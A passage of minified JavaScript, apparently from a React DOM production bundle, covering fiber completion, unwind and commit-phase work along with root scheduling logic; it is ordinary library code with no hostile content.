                break;
              case "select":
                ((e.multiple = !!r.multiple),
                  (s = r.value),
                  s != null
                    ? on(e, !!r.multiple, s, !1)
                    : r.defaultValue != null &&
                      on(e, !!r.multiple, r.defaultValue, !0));
                break;
              default:
                typeof i.onClick == "function" && (e.onclick = cl);
            }
            switch (n) {
              case "button":
              case "input":
              case "select":
              case "textarea":
                r = !!r.autoFocus;
                break e;
              case "img":
                r = !0;
                break e;
              default:
                r = !1;
            }
          }
          r && (t.flags |= 4);
        }
        t.ref !== null && ((t.flags |= 512), (t.flags |= 2097152));
      }
      return (ae(t), null);
    case 6:
      if (e && t.stateNode != null) bc(e, t, e.memoizedProps, r);
      else {
        if (typeof r != "string" && t.stateNode === null) throw Error(S(166));
        if (((n = Bt(or.current)), Bt(Qe.current), $r(t))) {
          if (
            ((r = t.stateNode),
            (n = t.memoizedProps),
            (r[He] = t),
            (s = r.nodeValue !== n) && ((e = ke), e !== null))
          )
            switch (e.tag) {
              case 3:
                Tr(r.nodeValue, n, (e.mode & 1) !== 0);
                break;
              case 5:
                e.memoizedProps.suppressHydrationWarning !== !0 &&
                  Tr(r.nodeValue, n, (e.mode & 1) !== 0);
            }
          s && (t.flags |= 4);
        } else
          ((r = (n.nodeType === 9 ? n : n.ownerDocument).createTextNode(r)),
            (r[He] = t),
            (t.stateNode = r));
      }
      return (ae(t), null);
    case 13:
      if (
        (W(H),
        (r = t.memoizedState),
        e === null ||
          (e.memoizedState !== null && e.memoizedState.dehydrated !== null))
      ) {
        if (b && we !== null && t.mode & 1 && !(t.flags & 128))
          (sc(), vn(), (t.flags |= 98560), (s = !1));
        else if (((s = $r(t)), r !== null && r.dehydrated !== null)) {
          if (e === null) {
            if (!s) throw Error(S(318));
            if (
              ((s = t.memoizedState),
              (s = s !== null ? s.dehydrated : null),
              !s)
            )
              throw Error(S(317));
            s[He] = t;
          } else
            (vn(),
              !(t.flags & 128) && (t.memoizedState = null),
              (t.flags |= 4));
          (ae(t), (s = !1));
        } else (ze !== null && (ys(ze), (ze = null)), (s = !0));
        if (!s) return t.flags & 65536 ? t : null;
      }
      return t.flags & 128
        ? ((t.lanes = n), t)
        : ((r = r !== null),
          r !== (e !== null && e.memoizedState !== null) &&
            r &&
            ((t.child.flags |= 8192),
            t.mode & 1 &&
              (e === null || H.current & 1 ? ee === 0 && (ee = 3) : fo())),
          t.updateQueue !== null && (t.flags |= 4),
          ae(t),
          null);
    case 4:
      return (
        gn(),
        ds(e, t),
        e === null && rr(t.stateNode.containerInfo),
        ae(t),
        null
      );
    case 10:
      return (Ys(t.type._context), ae(t), null);
    case 17:
      return (ge(t.type) && dl(), ae(t), null);
    case 19:
      if ((W(H), (s = t.memoizedState), s === null)) return (ae(t), null);
      if (((r = (t.flags & 128) !== 0), (o = s.rendering), o === null))
        if (r) $n(s, !1);
        else {
          if (ee !== 0 || (e !== null && e.flags & 128))
            for (e = t.child; e !== null; ) {
              if (((o = gl(e)), o !== null)) {
                for (
                  t.flags |= 128,
                    $n(s, !1),
                    r = o.updateQueue,
                    r !== null && ((t.updateQueue = r), (t.flags |= 4)),
                    t.subtreeFlags = 0,
                    r = n,
                    n = t.child;
                  n !== null;
                )
                  ((s = n),
                    (e = r),
                    (s.flags &= 14680066),
                    (o = s.alternate),
                    o === null
                      ? ((s.childLanes = 0),
                        (s.lanes = e),
                        (s.child = null),
                        (s.subtreeFlags = 0),
                        (s.memoizedProps = null),
                        (s.memoizedState = null),
                        (s.updateQueue = null),
                        (s.dependencies = null),
                        (s.stateNode = null))
                      : ((s.childLanes = o.childLanes),
                        (s.lanes = o.lanes),
                        (s.child = o.child),
                        (s.subtreeFlags = 0),
                        (s.deletions = null),
                        (s.memoizedProps = o.memoizedProps),
                        (s.memoizedState = o.memoizedState),
                        (s.updateQueue = o.updateQueue),
                        (s.type = o.type),
                        (e = o.dependencies),
                        (s.dependencies =
                          e === null
                            ? null
                            : {
                                lanes: e.lanes,
                                firstContext: e.firstContext,
                              })),
                    (n = n.sibling));
                return (A(H, (H.current & 1) | 2), t.child);
              }
              e = e.sibling;
            }
          s.tail !== null &&
            K() > jn &&
            ((t.flags |= 128), (r = !0), $n(s, !1), (t.lanes = 4194304));
        }
      else {
        if (!r)
          if (((e = gl(o)), e !== null)) {
            if (
              ((t.flags |= 128),
              (r = !0),
              (n = e.updateQueue),
              n !== null && ((t.updateQueue = n), (t.flags |= 4)),
              $n(s, !0),
              s.tail === null && s.tailMode === "hidden" && !o.alternate && !b)
            )
              return (ae(t), null);
          } else
            2 * K() - s.renderingStartTime > jn &&
              n !== 1073741824 &&
              ((t.flags |= 128), (r = !0), $n(s, !1), (t.lanes = 4194304));
        s.isBackwards
          ? ((o.sibling = t.child), (t.child = o))
          : ((n = s.last),
            n !== null ? (n.sibling = o) : (t.child = o),
            (s.last = o));
      }
      return s.tail !== null
        ? ((t = s.tail),
          (s.rendering = t),
          (s.tail = t.sibling),
          (s.renderingStartTime = K()),
          (t.sibling = null),
          (n = H.current),
          A(H, r ? (n & 1) | 2 : n & 1),
          t)
        : (ae(t), null);
    case 22:
    case 23:
      return (
        co(),
        (r = t.memoizedState !== null),
        e !== null && (e.memoizedState !== null) !== r && (t.flags |= 8192),
        r && t.mode & 1
          ? je & 1073741824 && (ae(t), t.subtreeFlags & 6 && (t.flags |= 8192))
          : ae(t),
        null
      );
    case 24:
      return null;
    case 25:
      return null;
  }
  throw Error(S(156, t.tag));
}
function Bh(e, t) {
  switch ((Hs(t), t.tag)) {
    case 1:
      return (
        ge(t.type) && dl(),
        (e = t.flags),
        e & 65536 ? ((t.flags = (e & -65537) | 128), t) : null
      );
    case 3:
      return (
        gn(),
        W(xe),
        W(ce),
        Zs(),
        (e = t.flags),
        e & 65536 && !(e & 128) ? ((t.flags = (e & -65537) | 128), t) : null
      );
    case 5:
      return (Js(t), null);
    case 13:
      if ((W(H), (e = t.memoizedState), e !== null && e.dehydrated !== null)) {
        if (t.alternate === null) throw Error(S(340));
        vn();
      }
      return (
        (e = t.flags),
        e & 65536 ? ((t.flags = (e & -65537) | 128), t) : null
      );
    case 19:
      return (W(H), null);
    case 4:
      return (gn(), null);
    case 10:
      return (Ys(t.type._context), null);
    case 22:
    case 23:
      return (co(), null);
    case 24:
      return null;
    default:
      return null;
  }
}
var zr = !1,
  ue = !1,
  zh = typeof WeakSet == "function" ? WeakSet : Set,
  P = null;
function ln(e, t) {
  var n = e.ref;
  if (n !== null)
    if (typeof n == "function")
      try {
        n(null);
      } catch (r) {
        q(e, t, r);
      }
    else n.current = null;
}
function fs(e, t, n) {
  try {
    n();
  } catch (r) {
    q(e, t, r);
  }
}
var Ca = !1;
function Fh(e, t) {
  if (((Ki = ol), (e = qu()), bs(e))) {
    if ("selectionStart" in e)
      var n = { start: e.selectionStart, end: e.selectionEnd };
    else
      e: {
        n = ((n = e.ownerDocument) && n.defaultView) || window;
        var r = n.getSelection && n.getSelection();
        if (r && r.rangeCount !== 0) {
          n = r.anchorNode;
          var i = r.anchorOffset,
            s = r.focusNode;
          r = r.focusOffset;
          try {
            (n.nodeType, s.nodeType);
          } catch {
            n = null;
            break e;
          }
          var o = 0,
            a = -1,
            u = -1,
            c = 0,
            h = 0,
            f = e,
            v = null;
          t: for (;;) {
            for (
              var y;
              f !== n || (i !== 0 && f.nodeType !== 3) || (a = o + i),
                f !== s || (r !== 0 && f.nodeType !== 3) || (u = o + r),
                f.nodeType === 3 && (o += f.nodeValue.length),
                (y = f.firstChild) !== null;
            )
              ((v = f), (f = y));
            for (;;) {
              if (f === e) break t;
              if (
                (v === n && ++c === i && (a = o),
                v === s && ++h === r && (u = o),
                (y = f.nextSibling) !== null)
              )
                break;
              ((f = v), (v = f.parentNode));
            }
            f = y;
          }
          n = a === -1 || u === -1 ? null : { start: a, end: u };
        } else n = null;
      }
    n = n || { start: 0, end: 0 };
  } else n = null;
  for (Xi = { focusedElem: e, selectionRange: n }, ol = !1, P = t; P !== null; )
    if (((t = P), (e = t.child), (t.subtreeFlags & 1028) !== 0 && e !== null))
      ((e.return = t), (P = e));
    else
      for (; P !== null; ) {
        t = P;
        try {
          var j = t.alternate;
          if (t.flags & 1024)
            switch (t.tag) {
              case 0:
              case 11:
              case 15:
                break;
              case 1:
                if (j !== null) {
                  var g = j.memoizedProps,
                    k = j.memoizedState,
                    m = t.stateNode,
                    p = m.getSnapshotBeforeUpdate(
                      t.elementType === t.type ? g : Ie(t.type, g),
                      k,
                    );
                  m.__reactInternalSnapshotBeforeUpdate = p;
                }
                break;
              case 3:
                var d = t.stateNode.containerInfo;
                d.nodeType === 1
                  ? (d.textContent = "")
                  : d.nodeType === 9 &&
                    d.documentElement &&
                    d.removeChild(d.documentElement);
                break;
              case 5:
              case 6:
              case 4:
              case 17:
                break;
              default:
                throw Error(S(163));
            }
        } catch (w) {
          q(t, t.return, w);
        }
        if (((e = t.sibling), e !== null)) {
          ((e.return = t.return), (P = e));
          break;
        }
        P = t.return;
      }
  return ((j = Ca), (Ca = !1), j);
}
function Qn(e, t, n) {
  var r = t.updateQueue;
  if (((r = r !== null ? r.lastEffect : null), r !== null)) {
    var i = (r = r.next);
    do {
      if ((i.tag & e) === e) {
        var s = i.destroy;
        ((i.destroy = void 0), s !== void 0 && fs(t, n, s));
      }
      i = i.next;
    } while (i !== r);
  }
}
function Fl(e, t) {
  if (
    ((t = t.updateQueue), (t = t !== null ? t.lastEffect : null), t !== null)
  ) {
    var n = (t = t.next);
    do {
      if ((n.tag & e) === e) {
        var r = n.create;
        n.destroy = r();
      }
      n = n.next;
    } while (n !== t);
  }
}
function hs(e) {
  var t = e.ref;
  if (t !== null) {
    var n = e.stateNode;
    switch (e.tag) {
      case 5:
        e = n;
        break;
      default:
        e = n;
    }
    typeof t == "function" ? t(e) : (t.current = e);
  }
}
function Uc(e) {
  var t = e.alternate;
  (t !== null && ((e.alternate = null), Uc(t)),
    (e.child = null),
    (e.deletions = null),
    (e.sibling = null),
    e.tag === 5 &&
      ((t = e.stateNode),
      t !== null &&
        (delete t[He], delete t[ir], delete t[Zi], delete t[yh], delete t[jh])),
    (e.stateNode = null),
    (e.return = null),
    (e.dependencies = null),
    (e.memoizedProps = null),
    (e.memoizedState = null),
    (e.pendingProps = null),
    (e.stateNode = null),
    (e.updateQueue = null));
}
function Hc(e) {
  return e.tag === 5 || e.tag === 3 || e.tag === 4;
}
function _a(e) {
  e: for (;;) {
    for (; e.sibling === null; ) {
      if (e.return === null || Hc(e.return)) return null;
      e = e.return;
    }
    for (
      e.sibling.return = e.return, e = e.sibling;
      e.tag !== 5 && e.tag !== 6 && e.tag !== 18;
    ) {
      if (e.flags & 2 || e.child === null || e.tag === 4) continue e;
      ((e.child.return = e), (e = e.child));
    }
    if (!(e.flags & 2)) return e.stateNode;
  }
}
function ps(e, t, n) {
  var r = e.tag;
  if (r === 5 || r === 6)
    ((e = e.stateNode),
      t
        ? n.nodeType === 8
          ? n.parentNode.insertBefore(e, t)
          : n.insertBefore(e, t)
        : (n.nodeType === 8
            ? ((t = n.parentNode), t.insertBefore(e, n))
            : ((t = n), t.appendChild(e)),
          (n = n._reactRootContainer),
          n != null || t.onclick !== null || (t.onclick = cl)));
  else if (r !== 4 && ((e = e.child), e !== null))
    for (ps(e, t, n), e = e.sibling; e !== null; )
      (ps(e, t, n), (e = e.sibling));
}
function ms(e, t, n) {
  var r = e.tag;
  if (r === 5 || r === 6)
    ((e = e.stateNode), t ? n.insertBefore(e, t) : n.appendChild(e));
  else if (r !== 4 && ((e = e.child), e !== null))
    for (ms(e, t, n), e = e.sibling; e !== null; )
      (ms(e, t, n), (e = e.sibling));
}
var le = null,
  Be = !1;
function at(e, t, n) {
  for (n = n.child; n !== null; ) (Vc(e, t, n), (n = n.sibling));
}
function Vc(e, t, n) {
  if (Ve && typeof Ve.onCommitFiberUnmount == "function")
    try {
      Ve.onCommitFiberUnmount(Pl, n);
    } catch {}
  switch (n.tag) {
    case 5:
      ue || ln(n, t);
    case 6:
      var r = le,
        i = Be;
      ((le = null),
        at(e, t, n),
        (le = r),
        (Be = i),
        le !== null &&
          (Be
            ? ((e = le),
              (n = n.stateNode),
              e.nodeType === 8 ? e.parentNode.removeChild(n) : e.removeChild(n))
            : le.removeChild(n.stateNode)));
      break;
    case 18:
      le !== null &&
        (Be
          ? ((e = le),
            (n = n.stateNode),
            e.nodeType === 8
              ? fi(e.parentNode, n)
              : e.nodeType === 1 && fi(e, n),
            er(e))
          : fi(le, n.stateNode));
      break;
    case 4:
      ((r = le),
        (i = Be),
        (le = n.stateNode.containerInfo),
        (Be = !0),
        at(e, t, n),
        (le = r),
        (Be = i));
      break;
    case 0:
    case 11:
    case 14:
    case 15:
      if (
        !ue &&
        ((r = n.updateQueue), r !== null && ((r = r.lastEffect), r !== null))
      ) {
        i = r = r.next;
        do {
          var s = i,
            o = s.destroy;
          ((s = s.tag),
            o !== void 0 && (s & 2 || s & 4) && fs(n, t, o),
            (i = i.next));
        } while (i !== r);
      }
      at(e, t, n);
      break;
    case 1:
      if (
        !ue &&
        (ln(n, t),
        (r = n.stateNode),
        typeof r.componentWillUnmount == "function")
      )
        try {
          ((r.props = n.memoizedProps),
            (r.state = n.memoizedState),
            r.componentWillUnmount());
        } catch (a) {
          q(n, t, a);
        }
      at(e, t, n);
      break;
    case 21:
      at(e, t, n);
      break;
    case 22:
      n.mode & 1
        ? ((ue = (r = ue) || n.memoizedState !== null), at(e, t, n), (ue = r))
        : at(e, t, n);
      break;
    default:
      at(e, t, n);
  }
}
function Ea(e) {
  var t = e.updateQueue;
  if (t !== null) {
    e.updateQueue = null;
    var n = e.stateNode;
    (n === null && (n = e.stateNode = new zh()),
      t.forEach(function (r) {
        var i = Qh.bind(null, e, r);
        n.has(r) || (n.add(r), r.then(i, i));
      }));
  }
}
function $e(e, t) {
  var n = t.deletions;
  if (n !== null)
    for (var r = 0; r < n.length; r++) {
      var i = n[r];
      try {
        var s = e,
          o = t,
          a = o;
        e: for (; a !== null; ) {
          switch (a.tag) {
            case 5:
              ((le = a.stateNode), (Be = !1));
              break e;
            case 3:
              ((le = a.stateNode.containerInfo), (Be = !0));
              break e;
            case 4:
              ((le = a.stateNode.containerInfo), (Be = !0));
              break e;
          }
          a = a.return;
        }
        if (le === null) throw Error(S(160));
        (Vc(s, o, i), (le = null), (Be = !1));
        var u = i.alternate;
        (u !== null && (u.return = null), (i.return = null));
      } catch (c) {
        q(i, t, c);
      }
    }
  if (t.subtreeFlags & 12854)
    for (t = t.child; t !== null; ) (Qc(t, e), (t = t.sibling));
}
function Qc(e, t) {
  var n = e.alternate,
    r = e.flags;
  switch (e.tag) {
    case 0:
    case 11:
    case 14:
    case 15:
      if (($e(t, e), be(e), r & 4)) {
        try {
          (Qn(3, e, e.return), Fl(3, e));
        } catch (g) {
          q(e, e.return, g);
        }
        try {
          Qn(5, e, e.return);
        } catch (g) {
          q(e, e.return, g);
        }
      }
      break;
    case 1:
      ($e(t, e), be(e), r & 512 && n !== null && ln(n, n.return));
      break;
    case 5:
      if (
        ($e(t, e),
        be(e),
        r & 512 && n !== null && ln(n, n.return),
        e.flags & 32)
      ) {
        var i = e.stateNode;
        try {
          Xn(i, "");
        } catch (g) {
          q(e, e.return, g);
        }
      }
      if (r & 4 && ((i = e.stateNode), i != null)) {
        var s = e.memoizedProps,
          o = n !== null ? n.memoizedProps : s,
          a = e.type,
          u = e.updateQueue;
        if (((e.updateQueue = null), u !== null))
          try {
            (a === "input" && s.type === "radio" && s.name != null && pu(i, s),
              Di(a, o));
            var c = Di(a, s);
            for (o = 0; o < u.length; o += 2) {
              var h = u[o],
                f = u[o + 1];
              h === "style"
                ? yu(i, f)
                : h === "dangerouslySetInnerHTML"
                  ? xu(i, f)
                  : h === "children"
                    ? Xn(i, f)
                    : Ps(i, h, f, c);
            }
            switch (a) {
              case "input":
                Ii(i, s);
                break;
              case "textarea":
                mu(i, s);
                break;
              case "select":
                var v = i._wrapperState.wasMultiple;
                i._wrapperState.wasMultiple = !!s.multiple;
                var y = s.value;
                y != null
                  ? on(i, !!s.multiple, y, !1)
                  : v !== !!s.multiple &&
                    (s.defaultValue != null
                      ? on(i, !!s.multiple, s.defaultValue, !0)
                      : on(i, !!s.multiple, s.multiple ? [] : "", !1));
            }
            i[ir] = s;
          } catch (g) {
            q(e, e.return, g);
          }
      }
      break;
    case 6:
      if (($e(t, e), be(e), r & 4)) {
        if (e.stateNode === null) throw Error(S(162));
        ((i = e.stateNode), (s = e.memoizedProps));
        try {
          i.nodeValue = s;
        } catch (g) {
          q(e, e.return, g);
        }
      }
      break;
    case 3:
      if (
        ($e(t, e), be(e), r & 4 && n !== null && n.memoizedState.isDehydrated)
      )
        try {
          er(t.containerInfo);
        } catch (g) {
          q(e, e.return, g);
        }
      break;
    case 4:
      ($e(t, e), be(e));
      break;
    case 13:
      ($e(t, e),
        be(e),
        (i = e.child),
        i.flags & 8192 &&
          ((s = i.memoizedState !== null),
          (i.stateNode.isHidden = s),
          !s ||
            (i.alternate !== null && i.alternate.memoizedState !== null) ||
            (ao = K())),
        r & 4 && Ea(e));
      break;
    case 22:
      if (
        ((h = n !== null && n.memoizedState !== null),
        e.mode & 1 ? ((ue = (c = ue) || h), $e(t, e), (ue = c)) : $e(t, e),
        be(e),
        r & 8192)
      ) {
        if (
          ((c = e.memoizedState !== null),
          (e.stateNode.isHidden = c) && !h && e.mode & 1)
        )
          for (P = e, h = e.child; h !== null; ) {
            for (f = P = h; P !== null; ) {
              switch (((v = P), (y = v.child), v.tag)) {
                case 0:
                case 11:
                case 14:
                case 15:
                  Qn(4, v, v.return);
                  break;
                case 1:
                  ln(v, v.return);
                  var j = v.stateNode;
                  if (typeof j.componentWillUnmount == "function") {
                    ((r = v), (n = v.return));
                    try {
                      ((t = r),
                        (j.props = t.memoizedProps),
                        (j.state = t.memoizedState),
                        j.componentWillUnmount());
                    } catch (g) {
                      q(r, n, g);
                    }
                  }
                  break;
                case 5:
                  ln(v, v.return);
                  break;
                case 22:
                  if (v.memoizedState !== null) {
                    Pa(f);
                    continue;
                  }
              }
              y !== null ? ((y.return = v), (P = y)) : Pa(f);
            }
            h = h.sibling;
          }
        e: for (h = null, f = e; ; ) {
          if (f.tag === 5) {
            if (h === null) {
              h = f;
              try {
                ((i = f.stateNode),
                  c
                    ? ((s = i.style),
                      typeof s.setProperty == "function"
                        ? s.setProperty("display", "none", "important")
                        : (s.display = "none"))
                    : ((a = f.stateNode),
                      (u = f.memoizedProps.style),
                      (o =
                        u != null && u.hasOwnProperty("display")
                          ? u.display
                          : null),
                      (a.style.display = gu("display", o))));
              } catch (g) {
                q(e, e.return, g);
              }
            }
          } else if (f.tag === 6) {
            if (h === null)
              try {
                f.stateNode.nodeValue = c ? "" : f.memoizedProps;
              } catch (g) {
                q(e, e.return, g);
              }
          } else if (
            ((f.tag !== 22 && f.tag !== 23) ||
              f.memoizedState === null ||
              f === e) &&
            f.child !== null
          ) {
            ((f.child.return = f), (f = f.child));
            continue;
          }
          if (f === e) break e;
          for (; f.sibling === null; ) {
            if (f.return === null || f.return === e) break e;
            (h === f && (h = null), (f = f.return));
          }
          (h === f && (h = null),
            (f.sibling.return = f.return),
            (f = f.sibling));
        }
      }
      break;
    case 19:
      ($e(t, e), be(e), r & 4 && Ea(e));
      break;
    case 21:
      break;
    default:
      ($e(t, e), be(e));
  }
}
function be(e) {
  var t = e.flags;
  if (t & 2) {
    try {
      e: {
        for (var n = e.return; n !== null; ) {
          if (Hc(n)) {
            var r = n;
            break e;
          }
          n = n.return;
        }
        throw Error(S(160));
      }
      switch (r.tag) {
        case 5:
          var i = r.stateNode;
          r.flags & 32 && (Xn(i, ""), (r.flags &= -33));
          var s = _a(e);
          ms(e, s, i);
          break;
        case 3:
        case 4:
          var o = r.stateNode.containerInfo,
            a = _a(e);
          ps(e, a, o);
          break;
        default:
          throw Error(S(161));
      }
    } catch (u) {
      q(e, e.return, u);
    }
    e.flags &= -3;
  }
  t & 4096 && (e.flags &= -4097);
}
function Ah(e, t, n) {
  ((P = e), qc(e));
}
function qc(e, t, n) {
  for (var r = (e.mode & 1) !== 0; P !== null; ) {
    var i = P,
      s = i.child;
    if (i.tag === 22 && r) {
      var o = i.memoizedState !== null || zr;
      if (!o) {
        var a = i.alternate,
          u = (a !== null && a.memoizedState !== null) || ue;
        a = zr;
        var c = ue;
        if (((zr = o), (ue = u) && !c))
          for (P = i; P !== null; )
            ((o = P),
              (u = o.child),
              o.tag === 22 && o.memoizedState !== null
                ? Ra(i)
                : u !== null
                  ? ((u.return = o), (P = u))
                  : Ra(i));
        for (; s !== null; ) ((P = s), qc(s), (s = s.sibling));
        ((P = i), (zr = a), (ue = c));
      }
      La(e);
    } else
      i.subtreeFlags & 8772 && s !== null ? ((s.return = i), (P = s)) : La(e);
  }
}
function La(e) {
  for (; P !== null; ) {
    var t = P;
    if (t.flags & 8772) {
      var n = t.alternate;
      try {
        if (t.flags & 8772)
          switch (t.tag) {
            case 0:
            case 11:
            case 15:
              ue || Fl(5, t);
              break;
            case 1:
              var r = t.stateNode;
              if (t.flags & 4 && !ue)
                if (n === null) r.componentDidMount();
                else {
                  var i =
                    t.elementType === t.type
                      ? n.memoizedProps
                      : Ie(t.type, n.memoizedProps);
                  r.componentDidUpdate(
                    i,
                    n.memoizedState,
                    r.__reactInternalSnapshotBeforeUpdate,
                  );
                }
              var s = t.updateQueue;
              s !== null && fa(t, s, r);
              break;
            case 3:
              var o = t.updateQueue;
              if (o !== null) {
                if (((n = null), t.child !== null))
                  switch (t.child.tag) {
                    case 5:
                      n = t.child.stateNode;
                      break;
                    case 1:
                      n = t.child.stateNode;
                  }
                fa(t, o, n);
              }
              break;
            case 5:
              var a = t.stateNode;
              if (n === null && t.flags & 4) {
                n = a;
                var u = t.memoizedProps;
                switch (t.type) {
                  case "button":
                  case "input":
                  case "select":
                  case "textarea":
                    u.autoFocus && n.focus();
                    break;
                  case "img":
                    u.src && (n.src = u.src);
                }
              }
              break;
            case 6:
              break;
            case 4:
              break;
            case 12:
              break;
            case 13:
              if (t.memoizedState === null) {
                var c = t.alternate;
                if (c !== null) {
                  var h = c.memoizedState;
                  if (h !== null) {
                    var f = h.dehydrated;
                    f !== null && er(f);
                  }
                }
              }
              break;
            case 19:
            case 17:
            case 21:
            case 22:
            case 23:
            case 25:
              break;
            default:
              throw Error(S(163));
          }
        ue || (t.flags & 512 && hs(t));
      } catch (v) {
        q(t, t.return, v);
      }
    }
    if (t === e) {
      P = null;
      break;
    }
    if (((n = t.sibling), n !== null)) {
      ((n.return = t.return), (P = n));
      break;
    }
    P = t.return;
  }
}
function Pa(e) {
  for (; P !== null; ) {
    var t = P;
    if (t === e) {
      P = null;
      break;
    }
    var n = t.sibling;
    if (n !== null) {
      ((n.return = t.return), (P = n));
      break;
    }
    P = t.return;
  }
}
function Ra(e) {
  for (; P !== null; ) {
    var t = P;
    try {
      switch (t.tag) {
        case 0:
        case 11:
        case 15:
          var n = t.return;
          try {
            Fl(4, t);
          } catch (u) {
            q(t, n, u);
          }
          break;
        case 1:
          var r = t.stateNode;
          if (typeof r.componentDidMount == "function") {
            var i = t.return;
            try {
              r.componentDidMount();
            } catch (u) {
              q(t, i, u);
            }
          }
          var s = t.return;
          try {
            hs(t);
          } catch (u) {
            q(t, s, u);
          }
          break;
        case 5:
          var o = t.return;
          try {
            hs(t);
          } catch (u) {
            q(t, o, u);
          }
      }
    } catch (u) {
      q(t, t.return, u);
    }
    if (t === e) {
      P = null;
      break;
    }
    var a = t.sibling;
    if (a !== null) {
      ((a.return = t.return), (P = a));
      break;
    }
    P = t.return;
  }
}
var Dh = Math.ceil,
  wl = st.ReactCurrentDispatcher,
  so = st.ReactCurrentOwner,
  Re = st.ReactCurrentBatchConfig,
  B = 0,
  re = null,
  G = null,
  ie = 0,
  je = 0,
  sn = _t(0),
  ee = 0,
  dr = null,
  Wt = 0,
  Al = 0,
  oo = 0,
  qn = null,
  me = null,
  ao = 0,
  jn = 1 / 0,
  Xe = null,
  kl = !1,
  vs = null,
  jt = null,
  Fr = !1,
  pt = null,
  Nl = 0,
  Yn = 0,
  xs = null,
  Xr = -1,
  Gr = 0;
function fe() {
  return B & 6 ? K() : Xr !== -1 ? Xr : (Xr = K());
}
function wt(e) {
  return e.mode & 1
    ? B & 2 && ie !== 0
      ? ie & -ie
      : kh.transition !== null
        ? (Gr === 0 && (Gr = Mu()), Gr)
        : ((e = F),
          e !== 0 || ((e = window.event), (e = e === void 0 ? 16 : Au(e.type))),
          e)
    : 1;
}
function Ae(e, t, n, r) {
  if (50 < Yn) throw ((Yn = 0), (xs = null), Error(S(185)));
  (pr(e, n, r),
    (!(B & 2) || e !== re) &&
      (e === re && (!(B & 2) && (Al |= n), ee === 4 && ft(e, ie)),
      ye(e, r),
      n === 1 && B === 0 && !(t.mode & 1) && ((jn = K() + 500), Il && Et())));
}
function ye(e, t) {
  var n = e.callbackNode;
  kf(e, t);
  var r = sl(e, e === re ? ie : 0);
  if (r === 0)
    (n !== null && Do(n), (e.callbackNode = null), (e.callbackPriority = 0));
  else if (((t = r & -r), e.callbackPriority !== t)) {
    if ((n != null && Do(n), t === 1))
      (e.tag === 0 ? wh(Ma.bind(null, e)) : rc(Ma.bind(null, e)),
        xh(function () {
          !(B & 6) && Et();
        }),
        (n = null));
    else {
      switch (Tu(r)) {
        case 1:
          n = Is;
          break;
        case 4:
          n = Pu;
          break;
        case 16:
          n = il;
          break;
        case 536870912:
          n = Ru;
          break;
        default:
          n = il;
      }
      n = td(n, Yc.bind(null, e));
    }
    ((e.callbackPriority = t), (e.callbackNode = n));
  }
}
function Yc(e, t) {
  if (((Xr = -1), (Gr = 0), B & 6)) throw Error(S(327));
  var n = e.callbackNode;
  if (fn() && e.callbackNode !== n) return null;
  var r = sl(e, e === re ? ie : 0);
  if (r === 0) return null;
  if (r & 30 || r & e.expiredLanes || t) t = Sl(e, r);
  else {
    t = r;
    var i = B;
    B |= 2;
    var s = Xc();
    (re !== e || ie !== t) && ((Xe = null), (jn = K() + 500), zt(e, t));
    do
      try {
        bh();
        break;
      } catch (a) {
        Kc(e, a);
      }
    while (1);
    (qs(),
      (wl.current = s),
      (B = i),
      G !== null ? (t = 0) : ((re = null), (ie = 0), (t = ee)));
  }
  if (t !== 0) {
    if (
      (t === 2 && ((i = Hi(e)), i !== 0 && ((r = i), (t = gs(e, i)))), t === 1)
    )
      throw ((n = dr), zt(e, 0), ft(e, r), ye(e, K()), n);
    if (t === 6) ft(e, r);
    else {
      if (
        ((i = e.current.alternate),
        !(r & 30) &&
          !Oh(i) &&
          ((t = Sl(e, r)),
          t === 2 && ((s = Hi(e)), s !== 0 && ((r = s), (t = gs(e, s)))),
          t === 1))
      )
        throw ((n = dr), zt(e, 0), ft(e, r), ye(e, K()), n);
      switch (((e.finishedWork = i), (e.finishedLanes = r), t)) {
        case 0:
        case 1:
          throw Error(S(345));
        case 2:
          Tt(e, me, Xe);
          break;
        case 3:
          if (
            (ft(e, r), (r & 130023424) === r && ((t = ao + 500 - K()), 10 < t))
          ) {
            if (sl(e, 0) !== 0) break;
            if (((i = e.suspendedLanes), (i & r) !== r)) {
              (fe(), (e.pingedLanes |= e.suspendedLanes & i));
              break;
            }
            e.timeoutHandle = Ji(Tt.bind(null, e, me, Xe), t);
            break;
          }
          Tt(e, me, Xe);
          break;
        case 4:
          if ((ft(e, r), (r & 4194240) === r)) break;
          for (t = e.eventTimes, i = -1; 0 < r; ) {
            var o = 31 - Fe(r);
            ((s = 1 << o), (o = t[o]), o > i && (i = o), (r &= ~s));
          }
          if (
            ((r = i),
            (r = K() - r),
            (r =
              (120 > r
                ? 120
                : 480 > r
                  ? 480
                  : 1080 > r
                    ? 1080
                    : 1920 > r
                      ? 1920
                      : 3e3 > r
                        ? 3e3
                        : 4320 > r
                          ? 4320
                          : 1960 * Dh(r / 1960)) - r),
            10 < r)
          ) {
            e.timeoutHandle = Ji(Tt.bind(null, e, me, Xe), r);
            break;
          }
          Tt(e, me, Xe);
          break;
        case 5:
          Tt(e, me, Xe);
          break;
        default:
          throw Error(S(329));
      }
    }
  }
  return (ye(e, K()), e.callbackNode === n ? Yc.bind(null, e) : null);
}
function gs(e, t) {
  var n = qn;
  return (
    e.current.memoizedState.isDehydrated && (zt(e, t).flags |= 256),
    (e = Sl(e, t)),
    e !== 2 && ((t = me), (me = n), t !== null && ys(t)),
    e
  );
}
function ys(e) {
  me === null ? (me = e) : me.push.apply(me, e);
}
function Oh(e) {
  for (var t = e; ; ) {
    if (t.flags & 16384) {
      var n = t.updateQueue;
      if (n !== null && ((n = n.stores), n !== null))
        for (var r = 0; r < n.length; r++) {
          var i = n[r],
            s = i.getSnapshot;
          i = i.value;
          try {
            if (!De(s(), i)) return !1;
          } catch {
            return !1;
          }
        }
    }
    if (((n = t.child), t.subtreeFlags & 16384 && n !== null))
      ((n.return = t), (t = n));
    else {
      if (t === e) break;
      for (; t.sibling === null; ) {
        if (t.return === null || t.return === e) return !0;
        t = t.return;
      }
      ((t.sibling.return = t.return), (t = t.sibling));
    }
  }
  return !0;
}
function ft(e, t) {
  for (
    t &= ~oo,
      t &= ~Al,
      e.suspendedLanes |= t,
      e.pingedLanes &= ~t,
      e = e.expirationTimes;
    0 < t;
  ) {
    var n = 31 - Fe(t),
      r = 1 << n;
    ((e[n] = -1), (t &= ~r));
  }
}
function Ma(e) {
  if (B & 6) throw Error(S(327));
  fn();
  var t = sl(e, 0);
  if (!(t & 1)) return (ye(e, K()), null);
  var n = Sl(e, t);
  if (e.tag !== 0 && n === 2) {
    var r = Hi(e);
    r !== 0 && ((t = r), (n = gs(e, r)));
  }
